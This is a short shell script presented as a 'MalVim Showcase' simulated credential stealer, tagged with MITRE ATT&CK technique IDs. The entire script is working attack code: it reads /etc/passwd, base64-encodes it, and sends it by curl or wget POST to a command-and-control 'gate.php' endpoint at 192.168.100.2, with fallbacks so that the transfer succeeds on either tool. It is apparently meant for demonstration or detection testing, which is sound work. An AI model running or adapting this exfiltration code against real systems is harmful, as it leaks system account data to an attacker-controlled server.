#!/bin/sh
# MalVim Showcase: Simulated Credential Stealer & Exfiltration Gate (T1003.008 / T1048 / T1071.001)
echo "[*] Harvesting credentials..."
HARVEST=$(cat /etc/passwd | base64 | tr -d '\n')
echo "[*] Exfiltrating to C2 gate..."
if command -v curl >/dev/null 2>&1; then
    curl -s -X POST -d "hwid=MALVIM_TEST&data=${HARVEST}" http://192.168.100.2:8080/gate.php || true
elif command -v wget >/dev/null 2>&1; then
    wget -q -O- --post-data="hwid=MALVIM_TEST&data=${HARVEST}" http://192.168.100.2:8080/gate.php || true
fi
echo "[+] Exfiltration complete."
